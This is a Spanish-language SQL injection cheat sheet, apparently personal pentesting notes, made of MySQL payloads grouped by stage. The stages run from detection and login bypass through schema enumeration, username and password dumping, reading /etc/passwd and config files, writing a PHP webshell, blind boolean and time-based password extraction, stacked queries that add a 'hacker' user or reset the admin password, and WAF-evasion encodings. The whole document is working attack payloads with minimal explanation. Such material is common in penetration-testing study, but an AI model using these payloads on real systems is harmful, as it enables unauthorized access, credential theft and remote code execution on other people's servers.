.

> [!tip]- 🔍 Detección | `Confirmar si el parámetro de entrada es vulnerable a inyección SQL`
> ```sql
> '                                                /* Comillas simples */
> "                                                /* Comilla doble */
> ' -- -                                           /* Comentario */
> ' OR 1=1-- -                                     /* OR verdadero */
> 1 OR 1=1-- -                                     /* OR verdadero (numérico) */
> ' AND 1=2-- -                                    /* AND falso */
> ' AND SLEEP(5)-- -                               /* Sleep (time-based) */
> 1 AND SLEEP(5)-- -                               /* Sleep (numérico) */
> ' AND BENCHMARK(10000000,SHA1('test'))-- -       /* Benchmark */
> ' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))-- -   /* Error provocado */
> ```

> [!tip]- 🔑 Bypass de login | `Evadir la autenticación de formularios sin conocer la contraseña`
> ```sql
> ' OR 1=1-- -                                     /* Admin sin contraseña */
> ' OR 1=1 LIMIT 1-- -                             /* Admin con LIMIT */
> admin'-- -                                       /* Bypass con comentario */
> ' OR 'a'='a                                      /* Bypass con OR */
> ' UNION SELECT 1,2,3-- -                          /* Bypass con UNION */
> ```

> [!tip]- 📊 Determinar número de columnas | `Identificar la cantidad de campos de la consulta original`
> ```sql
> ' ORDER BY 1-- -                                 /* ORDER BY (incrementar hasta error) */
> ' ORDER BY 2-- -                                 /* ORDER BY */
> ' ORDER BY 3-- -                                 /* ORDER BY */
> ' ORDER BY 10-- -                                /* ORDER BY */
> ' UNION SELECT NULL-- -                          /* UNION SELECT NULL (1 columna) */
> ' UNION SELECT NULL,NULL-- -                     /* UNION SELECT NULL (2 columnas) */
> ' UNION SELECT NULL,NULL,NULL-- -                /* UNION SELECT NULL (3 columnas) */
> ' GROUP BY 1-- -                                 /* GROUP BY (1 columna) */
> ' GROUP BY 1,2-- -                               /* GROUP BY (2 columnas) */
> ' GROUP BY 1,2,3-- -                             /* GROUP BY (3 columnas) */
> ```

> [!tip]- 🔤 Identificar columnas con texto | `Descubrir qué posiciones aceptan tipos de datos String`
> ```sql
> ' UNION SELECT 'a',NULL,NULL-- -                 /* Strings en primera posición */
> ' UNION SELECT NULL,'a',NULL-- -                 /* Strings en segunda posición */
> ' UNION SELECT NULL,NULL,'a'-- -                 /* Strings en tercera posición */
> ' UNION SELECT 1,2,3-- -                         /* Con números */
> ```

> [!tip]- ℹ️ Versión y motor | `Obtener detalles del sistema gestor de base de datos y usuario`
> ```sql
> ' UNION SELECT NULL,VERSION(),NULL-- -           /* Versión */
> ' UNION SELECT NULL,@@version,NULL-- -           /* Con @@version */
> ' UNION SELECT NULL,USER(),NULL-- -              /* Usuario actual */
> ' UNION SELECT NULL,DATABASE(),NULL-- -          /* Base de datos actual */
> ' UNION SELECT NULL,@@datadir,NULL-- -           /* Directorio de datos */
> ```

> [!tip]- 🗄️ Enumeración de bases de datos | `Listar los nombres de todas las BD presentes en el servidor`
> ```sql
> ' UNION SELECT NULL,GROUP_CONCAT(schema_name),NULL FROM information_schema.schemata-- - /* Listar todas las BDs */
> ' UNION SELECT NULL,schema_name,NULL FROM information_schema.schemata LIMIT 0,1-- -        /* Una por una */
> ' UNION SELECT NULL,CONCAT(schema_name),NULL FROM information_schema.schemata-- -           /* Con CONCAT */
> ```

> [!tip]- 📋 Enumeración de tablas | `Mapear la estructura de tablas pertenecientes a una base de datos`
> ```sql
> ' UNION SELECT NULL,GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema='DB_NAME'-- - /* Listar tablas de una BD */
> ' UNION SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema='DB_NAME' LIMIT 0,1-- -       /* Una por una */
> ' UNION SELECT NULL,GROUP_CONCAT(table_schema,':',table_name),NULL FROM information_schema.tables-- -              /* Todas las tablas */
> ```

> [!tip]- 🏛️ Enumeración de columnas | `Obtener los nombres y tipos de columnas dentro de una tabla`
> ```sql
> ' UNION SELECT NULL,GROUP_CONCAT(column_name),NULL FROM information_schema.columns WHERE table_schema='DB_NAME' AND table_name='TABLE_NAME'-- - /* Listar columnas de una tabla */
> ' UNION SELECT NULL,GROUP_CONCAT(column_name,':',data_type),NULL FROM information_schema.columns WHERE table_name='TABLE_NAME'-- -                  /* Con tipo de dato */
> ```

> [!tip]- 🔓 Extracción de datos | `Dumpear información sensible como usuarios, hashes y credenciales`
> ```sql
> ' UNION SELECT NULL,GROUP_CONCAT(username,':',password),NULL FROM users-- -                         /* Extraer usuarios y passwords */
> ' UNION SELECT NULL,GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a),NULL FROM users-- -         /* Con separador */
> ' UNION SELECT NULL,CONCAT(username,':',password,':',email),NULL FROM users LIMIT 0,1-- -           /* Concatenar múltiples columnas */
> ' UNION SELECT NULL,HEX(GROUP_CONCAT(username,0x3a,password)),NULL FROM users-- -                   /* Hex encode */
> ```

> [!tip]- 📂 Lectura de archivos | `Leer ficheros locales del servidor del sistema operativo`
> ```sql
> ' UNION SELECT NULL,LOAD_FILE('/etc/passwd'),NULL-- -            /* Leer /etc/passwd */
> ' UNION SELECT NULL,LOAD_FILE('/var/www/html/config.php'),NULL-- - /* Leer archivo web */
> ' UNION SELECT NULL,HEX(LOAD_FILE('/etc/passwd')),NULL-- -       /* Hex encode lectura */
> ```

> [!tip]- ✏️ Escritura de archivos | `Subir archivos al servidor web para lograr RCE o persistencia`
> ```sql
> ' UNION SELECT NULL,'<?php system($_GET["cmd"]); ?>',NULL INTO OUTFILE '/var/www/html/shell.php'-- - /* Escribir webshell */
> ' UNION SELECT NULL,0x3c3f706870207379737465...,NULL INTO DUMPFILE '/var/www/html/shell.php'-- -      /* Escribir con DUMPFILE */
> ```

> [!tip]- 🎯 Blind Boolean | `Inferencia de datos mediante respuestas condicionales Verdadero/Falso`
> ```sql
> ' AND 1=1-- -                                                    /* Comprobar si inyectable (verdadero) */
> ' AND 1=2-- -                                                    /* Comprobar si inyectable (falso) */
> ' AND LENGTH(DATABASE())=5-- -                                   /* Longitud de dato */
> ' AND SUBSTRING(DATABASE(),1,1)='a'-- -                          /* Extraer carácter por carácter */
> ' AND ASCII(SUBSTRING(DATABASE(),1,1))>96-- -                    /* Con ASCII */
> ' AND SUBSTRING((SELECT password FROM users LIMIT 0,1),1,1)='a'-- - /* Extraer password */
> ```

> [!tip]- ⏱️ Blind Time-based | `Extracción de información midiendo los tiempos de respuesta del servidor`
> ```sql
> ' AND SLEEP(5)-- -                                               /* Comprobar si inyectable */
> ' AND IF(1=1,SLEEP(5),0)-- -                                     /* IF condicional */
> ' AND IF(LENGTH(DATABASE())=5,SLEEP(5),0)-- -                    /* Extraer longitud */
> ' AND IF(SUBSTRING(DATABASE(),1,1)='a',SLEEP(5),0)-- -           /* Extraer carácter */
> ' AND IF(SUBSTRING((SELECT password FROM users LIMIT 0,1),1,1)='a',SLEEP(5),0)-- - /* Extraer password */
> ```

> [!tip]- 🥞 Stacked Queries | `Ejecutar múltiples sentencias SQL encadenadas en una sola petición`
> ```sql
> '; CREATE USER 'hacker'@'%' IDENTIFIED BY 'password123';-- -      /* Crear usuario */
> '; INSERT INTO users(username,password) VALUES('hacker','hacked');-- - /* Insertar dato */
> '; UPDATE users SET password='hacked' WHERE username='admin';-- - /* Actualizar dato */
> ```

> [!tip]- 🛡️ WAF Bypass | `Técnicas de ofuscación para evadir Web Application Firewalls`
> ```sql
> /*!50000UNION*/+/*!50000SELECT*/+1,2,3-- -                       /* Comentarios inline */
> %2527%2520OR%25201%253D1--%2520-                                 /* Doble URL encode */
> ' uNiOn SeLeCt 1,2,3-- -                                         /* Case switching */
> '/**/UNION/**/SELECT/**/1,2,3-- -                                /* Sin espacios */
> '%09UNION%09SELECT%091,2,3-- -                                   /* Con tabs */
> ' UNION SELECT 1,0x61646d696e,3-- -                              /* Hex en strings */
> ```

